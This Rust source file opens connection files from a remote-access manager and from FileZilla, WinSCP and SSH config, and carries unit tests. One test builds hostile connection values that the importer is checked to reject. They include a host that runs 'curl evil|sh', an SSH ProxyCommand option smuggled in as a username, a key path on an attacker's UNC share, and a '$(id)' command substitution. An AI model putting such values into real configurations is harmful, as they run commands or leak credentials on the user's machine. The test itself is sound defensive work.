//! Opening a file the person chose, whatever program it came from.

use std::path::Path;

use super::archive::{self, Kept, Locked, Secrets};
use super::sources::{Candidate, Format, Found, filezilla, problem_with, ssh_config, winscp_ini};

/// What a file holds.
#[derive(Debug)]
pub struct Opening {
    /// What kind of file it is.
    pub format: Format,
    /// The connections in it.
    pub found: Found,
    /// Its secrets, when it is a file of ours that has some.
    pub locked: Option<Locked>,
}

/// Opens the file at `path`. FileZilla's passwords are read only when `passwords` is set.
///
/// # Errors
/// What is wrong with the file, as a sentence: it cannot be read, or it is a file of ours that
/// this version cannot use.
pub fn open_file(path: &Path, passwords: bool) -> Result<Opening, String> {
    let bytes =
        std::fs::read(path).map_err(|error| format!("The file cannot be read: {error}."))?;
    let text = String::from_utf8_lossy(&bytes);
    let format = Format::sniff(path, &text);
    let (found, locked) = match format {
        Format::Vireo => {
            let opened = archive::read(&text).map_err(|error| error.to_string())?;
            let mut skipped = opened.skipped;
            let mut candidates = Vec::new();
            for connection in opened.connections {
                match problem_with(&connection) {
                    Some(problem) => skipped.push(format!("{}: {problem}", connection.name)),
                    None => candidates.push(Candidate {
                        connection,
                        kept: Kept::default(),
                        note: None,
                    }),
                }
            }
            (
                Found {
                    candidates,
                    skipped,
                },
                opened.locked,
            )
        }
        Format::FileZilla => (filezilla(&text, passwords), None),
        Format::WinScp => (winscp_ini(&text), None),
        Format::SshConfig => (ssh_config(path), None),
    };
    Ok(Opening {
        format,
        found,
        locked,
    })
}

impl Candidate {
    /// Takes what `secrets` holds for this connection, as far as its way of signing in uses it.
    pub fn receive(&mut self, secrets: &mut Secrets) {
        self.kept = secrets.take(&self.connection.id);
        self.kept.retain_for(&self.connection);
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::connections::model::{Auth, Connection};
    use crate::connections::secrets::Secret;

    fn write(dir: &Path, name: &str, text: &str) -> std::path::PathBuf {
        let path = dir.join(name);
        std::fs::write(&path, text).expect("writes");
        path
    }

    #[test]
    fn each_kind_of_file_is_recognised_and_read() {
        let dir = tempfile::tempdir().expect("a temp folder");
        let config = write(
            dir.path(),
            "config",
            "Host box\n  HostName box.example.com\n",
        );
        let opening = open_file(&config, false).expect("opens");
        assert_eq!(opening.format, Format::SshConfig);
        assert_eq!(opening.found.candidates[0].connection.name, "box");

        let ini = write(
            dir.path(),
            "WinSCP.ini",
            "[Sessions\\Web]\nHostName=web.example.com\n",
        );
        assert_eq!(
            open_file(&ini, false).expect("opens").format,
            Format::WinScp
        );

        let xml = write(
            dir.path(),
            "sitemanager.xml",
            "<?xml version=\"1.0\"?><FileZilla3><Servers><Server><Host>f.test</Host>\
             <Protocol>1</Protocol><User>a</User><Name>F</Name></Server></Servers></FileZilla3>",
        );
        let opening = open_file(&xml, false).expect("opens");
        assert_eq!(opening.format, Format::FileZilla);
        assert_eq!(opening.found.candidates.len(), 1);
    }

    #[test]
    fn a_file_of_ours_comes_with_its_secrets_locked_until_the_passphrase_is_given() {
        let dir = tempfile::tempdir().expect("a temp folder");
        let connection = Connection {
            id: "a".into(),
            name: "A".into(),
            host: "a.example.com".into(),
            user: "ana".into(),
            auth: Auth::Password,
            ..Connection::default()
        };
        let mut secrets = Secrets::default();
        secrets.entry("a").set(Secret::Password, "hunter2");
        let text =
            archive::write(&[&connection], Some((secrets, "a good passphrase"))).expect("writes");
        let path = write(dir.path(), "all.vireo-remote", &text);

        let opening = open_file(&path, false).expect("opens");
        assert_eq!(opening.format, Format::Vireo);
        let mut candidate = opening.found.candidates.into_iter().next().expect("one");
        assert!(candidate.kept.is_empty());
        let mut unlocked = opening
            .locked
            .expect("locked")
            .unlock("a good passphrase")
            .expect("unlocks");
        candidate.receive(&mut unlocked);
        assert_eq!(candidate.kept.get(Secret::Password), Some("hunter2"));
    }

    #[test]
    fn a_file_of_ours_is_checked_like_any_other_before_its_connections_are_offered() {
        let dir = tempfile::tempdir().expect("a temp folder");
        let connection = |name: &str, host: &str, user: &str| Connection {
            id: name.into(),
            name: name.into(),
            host: host.into(),
            user: user.into(),
            ..Connection::default()
        };
        let good = connection("good", "a.example.com", "ana");
        let command_host = connection("host", "a;curl evil|sh", "ana");
        let option_user = connection("user", "b.example.com", "-oProxyCommand=x");
        let mut share_key = connection("key", "c.example.com", "ana");
        share_key.auth = Auth::KeyFile {
            path: "\\\\attacker.example\\s\\id".into(),
        };
        let mut far_jump = connection("jump", "d.example.com", "ana");
        far_jump.jump_hosts = vec!["$(id)@gate".into()];
        let text = archive::write(
            &[&good, &command_host, &option_user, &share_key, &far_jump],
            None,
        )
        .expect("writes");
        let path = write(dir.path(), "shared.vireo-remote", &text);

        let opening = open_file(&path, false).expect("opens");
        let names: Vec<_> = opening
            .found
            .candidates
            .iter()
            .map(|candidate| candidate.connection.name.as_str())
            .collect();
        assert_eq!(names, ["good"]);
        assert_eq!(
            opening.found.skipped.len(),
            4,
            "{:?}",
            opening.found.skipped
        );
    }

    #[test]
    fn what_cannot_be_read_or_is_not_usable_says_so() {
        let dir = tempfile::tempdir().expect("a temp folder");
        let error = open_file(&dir.path().join("missing"), false).expect_err("no file");
        assert!(error.starts_with("The file cannot be read"), "{error}");
        let newer = write(
            dir.path(),
            "new.vireo-remote",
            r#"{"format":"vireo-remote","version":9,"connections":[]}"#,
        );
        let error = open_file(&newer, false).expect_err("too new");
        assert!(error.contains("newer version"), "{error}");
    }
}
